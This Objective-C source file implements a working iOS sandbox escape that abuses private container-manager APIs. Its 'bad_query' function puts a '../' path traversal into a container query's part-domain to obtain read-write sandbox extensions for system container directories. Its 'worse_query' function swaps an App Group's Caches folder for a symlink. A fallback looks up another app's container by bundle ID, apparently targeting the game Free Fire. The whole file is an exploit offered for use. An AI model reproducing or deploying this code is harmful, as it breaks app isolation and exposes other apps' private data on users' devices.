//
//  MCMQuery.m — bad_query + worse_query sobre libsystem_containermanager
//
//  Todo se resuelve con dlsym: el binario no enlaza la SPI privada en tiempo de
//  compilación, así que arranca igual en versiones donde falte un símbolo (se
//  reporta CORV_MCM_ERR_SYMS y la app sigue viva).
//
//  Orden de ataque (el mismo de 3106):
//    1. bad_query   class 13 + SystemGroup de MobileGestalt + traversal
//    2. worse_query class 7  + App Group propio + symlink de Library/Caches
//
//  Cada intento consume una extensión y se queda con el handle. El acceso es
//  para el proceso entero hasta que muere.
//
#import "MCMQuery.h"

#import <Foundation/Foundation.h>
#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#import <stdbool.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <dirent.h>
#import <errno.h>
#import <sys/stat.h>

// MARK: - Tabla de símbolos

typedef void *(*cq_create_fn)(void);
typedef void (*cq_set_u64_fn)(void *, uint64_t);
typedef void (*cq_set_id_fn)(void *, void *);
typedef void (*cq_set_str_fn)(void *, const char *);
typedef void *(*cq_single_fn)(void *);
typedef void (*cq_free_fn)(void *);
typedef char *(*cq_token_fn)(void *);
typedef int64_t (*sbx_consume_fn)(const char *);
typedef void *(*xpc_str_create_fn)(const char *);
typedef void *(*xpc_array_create_fn)(const void *, size_t);
typedef void (*xpc_array_set_str_fn)(void *, size_t, const char *);
typedef void (*xpc_release_fn)(void *);
typedef void *(*cq_get_error_fn)(void *);
typedef int (*cq_error_posix_fn)(void *);
typedef const char *(*cq_error_msg_fn)(void *);

// Objetos de contenedor: la activación de la extensión que trae el objeto es el
// otro primitivo que usa 3106 (container_object_sandbox_extension_activate).
typedef void *(*co_copy_fn)(void *);
typedef bool (*co_activate_fn)(void *, bool);
typedef const char *(*co_path_fn)(void *);
typedef const char *(*co_id_fn)(void *);
typedef void (*co_free_fn)(void *);

typedef struct {
    void *lib;

    cq_create_fn          query_create;
    cq_set_u64_fn         set_class;
    cq_set_id_fn          set_group_identifiers;
    cq_set_id_fn          set_identifiers;
    cq_set_u64_fn         op_set_flags;
    cq_set_u64_fn         op_set_part;
    cq_set_str_fn         op_set_part_domain;
    cq_single_fn          get_single_result;
    cq_free_fn            query_free;
    cq_token_fn           copy_sandbox_token;
    sbx_consume_fn        consume_extension;

    xpc_str_create_fn     xpc_string_create;
    xpc_array_create_fn   xpc_array_create;
    xpc_array_set_str_fn  xpc_array_set_string;
    xpc_release_fn        xpc_release;

    cq_get_error_fn       get_last_error;
    cq_error_posix_fn     error_get_posix;
    cq_error_msg_fn       error_get_message;

    co_copy_fn            object_copy;
    co_activate_fn        object_activate;
    co_path_fn            object_path;
    co_id_fn              object_identifier;
    co_free_fn            object_free;
} CorvMCMAPI;

static CorvMCMAPI g_api;
static int  g_load_state = 0;        // 0 = sin cargar, 1 = listo, -1 = sin API
static int  g_status = CORV_MCM_OK;
static int  g_handle_count = 0;
static int64_t g_handles[8];
static char g_backend[24] = "\xe2\x80\x94";   // "—"
static char g_detail[768] = "sin ejecutar";
static char g_lookup_path[1024] = "\xe2\x80\x94";

// MARK: - Utilidades

static int corv_mcm_container_count_impl(void) {
    const char *roots[] = {
        "/private/var/mobile/Containers/Data/Application",
        "/var/mobile/Containers/Data/Application"
    };
    int best = -1;
    for (int r = 0; r < 2; r++) {
        int fd = open(roots[r], O_RDONLY | O_DIRECTORY);
        if (fd < 0) continue;
        DIR *dir = fdopendir(fd);
        if (!dir) { close(fd); continue; }
        int count = 0;
        struct dirent *entry;
        while ((entry = readdir(dir)) != NULL) {
            if (entry->d_name[0] == '.') continue;
            count++;
        }
        closedir(dir);   // cierra también el fd
        if (count > best) best = count;
    }
    return best;
}

int corv_mcm_container_count(void) {
    return corv_mcm_container_count_impl();
}

int corv_mcm_status(void) { return g_status; }
const char *corv_mcm_backend(void)    { return g_backend; }
const char *corv_mcm_diagnostic(void) { return g_detail; }

// MARK: - Carga de la dylib

static BOOL corv_mcm_load(void) {
    if (g_load_state != 0) return g_load_state == 1;

    memset(&g_api, 0, sizeof(g_api));
    g_api.lib = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                       RTLD_NOW | RTLD_LOCAL);
    if (!g_api.lib) {
        g_load_state = -1;
        const char *why = dlerror();
        snprintf(g_detail, sizeof(g_detail),
                 "dlopen containermanager falló: %s", why ? why : "sin detalle");
        return NO;
    }

    g_api.query_create        = (cq_create_fn)dlsym(g_api.lib, "container_query_create");
    g_api.set_class           = (cq_set_u64_fn)dlsym(g_api.lib, "container_query_set_class");
    g_api.set_group_identifiers = (cq_set_id_fn)dlsym(g_api.lib, "container_query_set_group_identifiers");
    g_api.set_identifiers     = (cq_set_id_fn)dlsym(g_api.lib, "container_query_set_identifiers");
    g_api.op_set_flags        = (cq_set_u64_fn)dlsym(g_api.lib, "container_query_operation_set_flags");
    g_api.op_set_part         = (cq_set_u64_fn)dlsym(g_api.lib, "container_query_operation_set_part");
    g_api.op_set_part_domain  = (cq_set_str_fn)dlsym(g_api.lib, "container_query_operation_set_part_domain");
    g_api.get_single_result   = (cq_single_fn)dlsym(g_api.lib, "container_query_get_single_result");
    g_api.query_free          = (cq_free_fn)dlsym(g_api.lib, "container_query_free");
    g_api.copy_sandbox_token  = (cq_token_fn)dlsym(g_api.lib, "container_copy_sandbox_token");
    g_api.consume_extension   = (sbx_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

    g_api.get_last_error      = (cq_get_error_fn)dlsym(g_api.lib, "container_query_get_last_error");
    g_api.error_get_posix     = (cq_error_posix_fn)dlsym(g_api.lib, "container_error_get_posix_errno");
    g_api.error_get_message   = (cq_error_msg_fn)dlsym(g_api.lib, "container_error_get_message");

    // Opcionales: si faltan, bad_query sigue funcionando por copy_sandbox_token.
    g_api.object_copy         = (co_copy_fn)dlsym(g_api.lib, "container_object_copy");
    g_api.object_activate     = (co_activate_fn)dlsym(g_api.lib, "container_object_sandbox_extension_activate");
    g_api.object_path         = (co_path_fn)dlsym(g_api.lib, "container_object_get_path");
    g_api.object_identifier   = (co_id_fn)dlsym(g_api.lib, "container_object_get_identifier");
    g_api.object_free         = (co_free_fn)dlsym(g_api.lib, "container_object_free");

    // XPC: se usa para construir los identificadores que espera la query.
    g_api.xpc_string_create   = (xpc_str_create_fn)dlsym(RTLD_DEFAULT, "xpc_string_create");
    g_api.xpc_array_create    = (xpc_array_create_fn)dlsym(RTLD_DEFAULT, "xpc_array_create");
    g_api.xpc_array_set_string = (xpc_array_set_str_fn)dlsym(RTLD_DEFAULT, "xpc_array_set_string");
    g_api.xpc_release         = (xpc_release_fn)dlsym(RTLD_DEFAULT, "xpc_release");

    if (!g_api.query_create || !g_api.set_class || !g_api.set_group_identifiers ||
        !g_api.op_set_flags || !g_api.op_set_part || !g_api.get_single_result ||
        !g_api.query_free || !g_api.copy_sandbox_token || !g_api.consume_extension ||
        !g_api.xpc_string_create) {
        g_load_state = -1;
        snprintf(g_detail, sizeof(g_detail),
                 "faltan símbolos MCM en esta versión (create=%d class=%d group=%d flags=%d part=%d single=%d free=%d token=%d consume=%d)",
                 g_api.query_create != NULL, g_api.set_class != NULL,
                 g_api.set_group_identifiers != NULL, g_api.op_set_flags != NULL,
                 g_api.op_set_part != NULL, g_api.get_single_result != NULL,
                 g_api.query_free != NULL, g_api.copy_sandbox_token != NULL,
                 g_api.consume_extension != NULL);
        return NO;
    }

    g_load_state = 1;
    return YES;
}

int corv_mcm_available(void) {
    return corv_mcm_load() ? 1 : 0;
}

// MARK: - Lectura del error del daemon

static void corv_mcm_capture_error(void *query, char *out, size_t outLen) {
    out[0] = '\0';
    if (!g_api.get_last_error || !query) return;
    void *err = g_api.get_last_error(query);
    if (!err) return;
    int posix = g_api.error_get_posix ? g_api.error_get_posix(err) : 0;
    const char *msg = g_api.error_get_message ? g_api.error_get_message(err) : NULL;
    snprintf(out, outLen, "daemon posix=%d (%s)", posix, msg && msg[0] ? msg : "sin mensaje");
}

static void corv_mcm_store_handle(int64_t handle) {
    if (handle < 0) return;
    if (g_handle_count < (int)(sizeof(g_handles) / sizeof(g_handles[0]))) {
        g_handles[g_handle_count++] = handle;
    }
}

// MARK: - bad_query

/// Prefijo de salto: `niveles` veces "../" sin la barra final. El literal del
/// bad_query original son 8 niveles exactos (`../../../../../../../..`), que desde
/// <AppGroup>/Library/Caches caen en "/" y dejan el part-domain en la ruta pedida.
/// Se construye en vez de copiarse para no contar puntos a ojo.
static void corv_dots_prefix(int levels, char *out, size_t outLen) {
    out[0] = '\0';
    for (int i = 0; i < levels; i++) {
        size_t used = strlen(out);
        if (used + 3 >= outLen) break;
        memcpy(out + used, "../", 3);
        out[used + 3] = '\0';
    }
    size_t used = strlen(out);
    if (used > 0) out[used - 1] = '\0';   // fuera la última barra
}

/// true si la ruta se puede abrir como directorio (prueba real de acceso).
static BOOL corv_dir_openable(const char *path) {
    if (!path || path[0] != '/') return NO;
    int fd = open(path, O_RDONLY | O_DIRECTORY);
    if (fd < 0) return NO;
    close(fd);
    return YES;
}

/// Una pasada exacta de bad_query. Devuelve handle >= 0 o código negativo.
static int64_t corv_bad_query_once(const char *target, int levels, uint64_t flags,
                                   BOOL asArray, char *errOut, size_t errLen) {
    if (!target || target[0] != '/') return -255;

    char prefix[64];
    corv_dots_prefix(levels, prefix, sizeof(prefix));

    size_t len = strlen(prefix) + strlen(target) + 1;
    char *domain = malloc(len);
    if (!domain) return CORV_MCM_ERR_QUERY;
    snprintf(domain, len, "%s%s", prefix, target);

    void *query = g_api.query_create();
    if (!query) { free(domain); return CORV_MCM_ERR_QUERY; }

    void *identifier = NULL;
    if (asArray && g_api.xpc_array_create && g_api.xpc_array_set_string) {
        identifier = g_api.xpc_array_create(NULL, 0);
        if (identifier) {
            g_api.xpc_array_set_string(identifier, (size_t)-1,
                                       "systemgroup.com.apple.mobilegestaltcache");
        }
    }
    if (!identifier) {
        identifier = g_api.xpc_string_create("systemgroup.com.apple.mobilegestaltcache");
    }
    if (!identifier) {
        g_api.query_free(query);
        free(domain);
        return CORV_MCM_ERR_QUERY;
    }

    g_api.set_class(query, 13);            // MCMSharedSystemDataContainer
    g_api.set_group_identifiers(query, identifier);
    // Mismo orden que 3106: flags antes de part / part_domain.
    g_api.op_set_flags(query, flags);
    g_api.op_set_part(query, 3);           // Library/Caches es el punto de partida
    g_api.op_set_part_domain(query, domain);

    void *result = g_api.get_single_result(query);
    if (!result) {
        corv_mcm_capture_error(query, errOut, errLen);
        if (g_api.xpc_release) g_api.xpc_release(identifier);
        g_api.query_free(query);
        free(domain);
        return CORV_MCM_ERR_DENIED;
    }

    // Camino 1 — token + sandbox_extension_consume (bad_query clásico).
    char *token = g_api.copy_sandbox_token(result);
    if (token) {
        int64_t handle = g_api.consume_extension(token);
        free(token);
        if (handle >= 0) {
            if (g_api.xpc_release) g_api.xpc_release(identifier);
            g_api.query_free(query);
            free(domain);
            return handle;
        }
    }

    // Camino 2 — activar la extensión del propio objeto (container_object_copy +
    // container_object_sandbox_extension_activate). Es lo que usa 3106 en su
    // lookup por identificador y funciona donde el token viene vacío.
    if (g_api.object_activate) {
        void *object = g_api.object_copy ? g_api.object_copy(result) : result;
        bool activated = object ? g_api.object_activate(object, true) : false;
        const char *path = (object && g_api.object_path) ? g_api.object_path(object) : NULL;
        BOOL usable = activated && corv_dir_openable(path);
        if (!usable && path) {
            snprintf(errOut, errLen, "activación sin acceso a %s", path);
        }
        if (object && object != result && g_api.object_free) g_api.object_free(object);
        if (usable) {
            if (g_api.xpc_release) g_api.xpc_release(identifier);
            g_api.query_free(query);
            free(domain);
            return 0;   // extensión activada en el proceso; handle 0 = válido
        }
    }

    if (!token) snprintf(errOut, errLen, "el resultado no traía sandbox token");
    else if (errOut[0] == '\0') snprintf(errOut, errLen, "consume y activate rechazaron la extensión");

    if (g_api.xpc_release) g_api.xpc_release(identifier);
    g_api.query_free(query);
    free(domain);
    return token ? CORV_MCM_ERR_CONSUME : CORV_MCM_ERR_TOKEN;
}

/// Ruta relativa al contenedor: part-domain + traversal. Es el vector 3106.
static int corv_mcm_bad_query(const char *target, char *errOut, size_t errLen) {
    // El original son 8 saltos con el bit 39 (extensión read-write) y el bit 32
    // (incluir la ruta resuelta; lo necesita la activación por objeto). Los de
    // más son variantes para cuando el daemon endurece una combinación: 9 saltos
    // es el literal de worse_query y el bit 40 pide sólo lectura.
    struct { int levels; uint64_t flags; BOOL array; } tries[] = {
        { 8, 0x0000008100000000ULL, NO  },
        { 8, 0x0000008000000000ULL, NO  },
        { 9, 0x0000008100000000ULL, NO  },
        { 8, 0x0000008100000000ULL, YES },
        { 9, 0x0000008000000000ULL, NO  },
        { 9, 0x0000008100000000ULL, YES },
    };

    int last = CORV_MCM_ERR_DENIED;
    for (size_t i = 0; i < sizeof(tries) / sizeof(tries[0]); i++) {
        char why[256] = "";
        int64_t handle = corv_bad_query_once(target, tries[i].levels, tries[i].flags,
                                             tries[i].array, why, sizeof(why));
        if (handle >= 0) {
            corv_mcm_store_handle(handle);
            snprintf(g_backend, sizeof(g_backend), "bad_query");
            return CORV_MCM_OK;
        }
        last = (int)handle;
        snprintf(errOut, errLen, "%s", why[0] ? why : "rechazado");
    }
    return last;
}

// MARK: - worse_query (App Group + symlink en Library/Caches)

static NSString *corv_mcm_entitlement_group(void) {
    // SecTask evita enlazar Security.framework sólo para leer el entitlements.
    void *sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
    if (!sec) return nil;
    typedef void *(*sec_task_self_fn)(void);
    typedef void *(*sec_task_value_fn)(void *, void *, void *);
    sec_task_self_fn taskSelf = (sec_task_self_fn)dlsym(sec, "SecTaskCreateFromSelf");
    sec_task_value_fn taskValue = (sec_task_value_fn)dlsym(sec, "SecTaskCopyValueForEntitlement");
    if (!taskSelf || !taskValue) { dlclose(sec); return nil; }

    void *task = taskSelf();
    if (!task) { dlclose(sec); return nil; }

    NSString *key = @"com.apple.security.application-groups";
    CFTypeRef value = (CFTypeRef)taskValue(task, (__bridge void *)key, NULL);
    NSString *group = nil;
    if (value) {
        if (CFGetTypeID(value) == CFArrayGetTypeID()) {
            NSArray *list = (__bridge NSArray *)value;
            if (list.count > 0 && [list.firstObject isKindOfClass:[NSString class]]) {
                group = [list.firstObject copy];
            }
        }
        CFRelease(value);
    }
    CFRelease((CFTypeRef)task);
    dlclose(sec);
    return group;
}

const char *corv_mcm_group_name(void) {
    static char name[128] = "\xe2\x80\x94";
    static int loaded = 0;
    if (!loaded) {
        loaded = 1;
        NSString *group = corv_mcm_entitlement_group();
        if (group.length > 0) snprintf(name, sizeof(name), "%s", group.UTF8String);
    }
    return name;
}

static BOOL corv_mcm_swap_caches(NSString *groupPath, NSString *target,
                                 NSString *backupPath, NSString **why) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *caches = [groupPath stringByAppendingPathComponent:@"Library/Caches"];
    [fm removeItemAtPath:backupPath error:NULL];

    if ([fm fileExistsAtPath:caches]) {
        NSError *error = nil;
        if (![fm moveItemAtPath:caches toPath:backupPath error:&error]) {
            if (why) *why = [NSString stringWithFormat:@"no se pudo apartar Caches: %@",
                             error.localizedDescription];
            return NO;
        }
    }
    if (symlink(target.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
        if (why) *why = [NSString stringWithFormat:@"symlink falló errno=%d", errno];
        if ([fm fileExistsAtPath:backupPath]) {
            [fm moveItemAtPath:backupPath toPath:caches error:NULL];
        }
        return NO;
    }
    return YES;
}

static void corv_mcm_restore_caches(NSString *groupPath, NSString *backupPath) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *caches = [groupPath stringByAppendingPathComponent:@"Library/Caches"];
    [fm removeItemAtPath:caches error:NULL];
    if ([fm fileExistsAtPath:backupPath]) {
        [fm moveItemAtPath:backupPath toPath:caches error:NULL];
    } else {
        [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:NULL];
    }
}

static int corv_mcm_worse_query(const char *target, char *errOut, size_t errLen) {
    NSString *group = corv_mcm_entitlement_group();
    if (!group) {
        snprintf(errOut, errLen,
                 "worse_query necesita un App Group firmado (AltStore/SideStore/Sideloadly)");
        return CORV_MCM_ERR_GROUP;
    }
    NSURL *groupURL = [[NSFileManager defaultManager]
                       containerURLForSecurityApplicationGroupIdentifier:group];
    if (!groupURL) {
        snprintf(errOut, errLen, "el App Group %s no tiene contenedor", group.UTF8String);
        return CORV_MCM_ERR_GROUP;
    }

    NSString *groupPath = groupURL.path;
    NSString *backup = [groupPath stringByAppendingPathComponent:@"Library/.corv-caches-backup"];
    NSString *targetString = [NSString stringWithUTF8String:target];
    NSString *why = nil;

    if (!targetString) {
        snprintf(errOut, errLen, "ruta objetivo no representable");
        return CORV_MCM_ERR_QUERY;
    }

    if (!corv_mcm_swap_caches(groupPath, targetString, backup, &why)) {
        const char *text = why.UTF8String;
        snprintf(errOut, errLen, "%s", text ? text : "swap falló");
        corv_mcm_restore_caches(groupPath, backup);
        return CORV_MCM_ERR_FS;
    }

    int64_t handle = -1;
    uint64_t flagSets[] = { 0x0000008000000000ULL, 0x0000000800000000ULL };
    for (int f = 0; f < 2 && handle < 0; f++) {
        void *query = g_api.query_create();
        if (!query) break;
        void *identifier = g_api.xpc_string_create(group.UTF8String);
        g_api.set_class(query, 7);          // MCMSharedDataContainer (App Group)
        g_api.set_group_identifiers(query, identifier);
        g_api.op_set_part(query, 3);        // Library/Caches (ya es el symlink)
        g_api.op_set_flags(query, flagSets[f]);

        void *result = g_api.get_single_result(query);
        if (result) {
            char *token = g_api.copy_sandbox_token(result);
            if (token) {
                handle = g_api.consume_extension(token);
                free(token);
            }
        } else {
            corv_mcm_capture_error(query, errOut, errLen);
        }
        if (g_api.xpc_release) g_api.xpc_release(identifier);
        g_api.query_free(query);
    }

    // El contenedor del grupo se devuelve a su estado normal pase lo que pase.
    corv_mcm_restore_caches(groupPath, backup);

    if (handle < 0) {
        if (errOut[0] == '\0') snprintf(errOut, errLen, "el daemon no firmó la extensión");
        return CORV_MCM_ERR_CONSUME;
    }
    corv_mcm_store_handle(handle);
    snprintf(g_backend, sizeof(g_backend), "worse_query");
    return CORV_MCM_OK;
}

// MARK: - lookup por identificador (container_object_sandbox_extension_activate)

int corv_mcm_lookup_app(const char *identifier) {
    if (!identifier || identifier[0] == '\0') return CORV_MCM_ERR_QUERY;
    if (!corv_mcm_load()) return g_api.lib ? CORV_MCM_ERR_SYMS : CORV_MCM_ERR_LIB;
    if (!g_api.set_identifiers || !g_api.object_activate || !g_api.object_path) {
        return CORV_MCM_ERR_NOAPI;
    }

    void *query = g_api.query_create();
    if (!query) return CORV_MCM_ERR_QUERY;

    void *ident = g_api.xpc_string_create(identifier);
    if (!ident) {
        g_api.query_free(query);
        return CORV_MCM_ERR_QUERY;
    }

    g_api.set_class(query, 2);            // MCMDataContainer (app de datos)
    g_api.set_identifiers(query, ident);  // por bundle id, no por grupo
    g_api.op_set_flags(query, 0x0000008100000000ULL);

    void *result = g_api.get_single_result(query);
    if (!result) {
        char why[192] = "";
        corv_mcm_capture_error(query, why, sizeof(why));
        snprintf(g_detail, sizeof(g_detail), "lookup %s: %s", identifier,
                 why[0] ? why : "el daemon devolvió 0 resultados");
        if (g_api.xpc_release) g_api.xpc_release(ident);
        g_api.query_free(query);
        return CORV_MCM_ERR_DENIED;
    }

    void *object = g_api.object_copy ? g_api.object_copy(result) : result;

    int64_t handle = -1;
    char *token = g_api.copy_sandbox_token(result);
    if (token) {
        handle = g_api.consume_extension(token);
        free(token);
    }

    bool activated = false;
    if (handle < 0 && object && g_api.object_activate) {
        activated = g_api.object_activate(object, true);
    }

    const char *path = (object && g_api.object_path) ? g_api.object_path(object) : NULL;
    BOOL usable = (handle >= 0 || activated) && corv_dir_openable(path);

    if (usable) {
        snprintf(g_lookup_path, sizeof(g_lookup_path), "%s", path);
        snprintf(g_detail, sizeof(g_detail), "lookup %s · %s", identifier, path);
    } else if (path) {
        snprintf(g_detail, sizeof(g_detail), "lookup %s sin acceso a %s", identifier, path);
    } else {
        snprintf(g_detail, sizeof(g_detail), "lookup %s sin ruta", identifier);
    }

    if (object && object != result && g_api.object_free) g_api.object_free(object);
    if (g_api.xpc_release) g_api.xpc_release(ident);
    g_api.query_free(query);

    return usable ? CORV_MCM_OK : CORV_MCM_ERR_CONSUME;
}

const char *corv_mcm_lookup_path(void) {
    return g_lookup_path;
}

int corv_mcm_target_ready(void) {
    return g_lookup_path[0] == '/' && corv_dir_openable(g_lookup_path) ? 1 : 0;
}

// MARK: - API principal

int corv_mcm_escape(void) {
    if (g_status == CORV_MCM_OK) return CORV_MCM_OK;

    if (!corv_mcm_load()) {
        g_status = g_api.lib ? CORV_MCM_ERR_SYMS : CORV_MCM_ERR_LIB;
        return g_status;
    }

    if (corv_mcm_container_count_impl() > 0) {
        g_status = CORV_MCM_OK;
        snprintf(g_backend, sizeof(g_backend), "sandbox");
        snprintf(g_detail, sizeof(g_detail),
                 "el árbol de contenedores ya era legible (%d apps)",
                 corv_mcm_container_count_impl());
        return CORV_MCM_OK;
    }

    const char *targets[] = {
        "/private/var/mobile/Containers",
        "/private/var/mobile/Containers/Data/Application",
        "/private/var/containers",
        "/private/var/containers/Bundle/Application"
    };
    const int targetCount = (int)(sizeof(targets) / sizeof(targets[0]));
    char badErr[256] = "";
    char worseErr[256] = "";
    int badLast = CORV_MCM_ERR_DENIED;
    int worseLast = CORV_MCM_ERR_GROUP;

    for (int i = 0; i < targetCount; i++) {
        int rc = corv_mcm_bad_query(targets[i], badErr, sizeof(badErr));
        if (rc == CORV_MCM_OK) {
            int visible = corv_mcm_container_count_impl();
            if (visible > 0) {
                g_status = CORV_MCM_OK;
                snprintf(g_detail, sizeof(g_detail), "bad_query · %s · %d contenedores",
                         targets[i], visible);
                return CORV_MCM_OK;
            }
            badLast = CORV_MCM_ERR_FS;
        } else {
            badLast = rc;
        }
    }

    // Plan B: App Group + symlink (sólo si hay App Group firmado).
    for (int i = 0; i < targetCount; i++) {
        int rc = corv_mcm_worse_query(targets[i], worseErr, sizeof(worseErr));
        if (rc == CORV_MCM_OK) {
            int visible = corv_mcm_container_count_impl();
            if (visible > 0) {
                g_status = CORV_MCM_OK;
                snprintf(g_detail, sizeof(g_detail), "worse_query · %s · %d contenedores",
                         targets[i], visible);
                return CORV_MCM_OK;
            }
            worseLast = CORV_MCM_ERR_FS;
        } else {
            worseLast = rc;
        }
    }

    // Plan C: lookup por identificador + activación por objeto. En un móvil sin
    // entitlement container-manager sólo devuelve el contenedor propio, pero en
    // las versiones donde la comprobación falta da acceso directo al del juego.
    static const char *apps[] = {
        "com.dts.freefireth",
        "com.apple.mobile.MobileHouseArrest"
    };
    for (size_t i = 0; i < sizeof(apps) / sizeof(apps[0]); i++) {
        int rc = corv_mcm_lookup_app(apps[i]);
        if (rc == CORV_MCM_OK) {
            g_status = CORV_MCM_OK;
            snprintf(g_backend, sizeof(g_backend), "lookup");
            return CORV_MCM_OK;      // g_detail ya lleva la ruta real
        }
        if (worseErr[0] == '\0') {
            snprintf(worseErr, sizeof(worseErr), "%s", g_detail);
        }
    }

    // El error que se muestra es el del vector primario (bad_query); el de
    // worse_query sólo aparece si el primero no dejó ni un mensaje.
    g_status = badLast != 0 ? badLast : CORV_MCM_ERR_DENIED;
    const char *why = badErr[0] ? badErr : (worseErr[0] ? worseErr : "el daemon no devolvió extensión");
    snprintf(g_detail, sizeof(g_detail), "%s%s", why,
             worseLast == CORV_MCM_ERR_GROUP ? " · worse_query sin App Group" : "");
    return g_status;
}
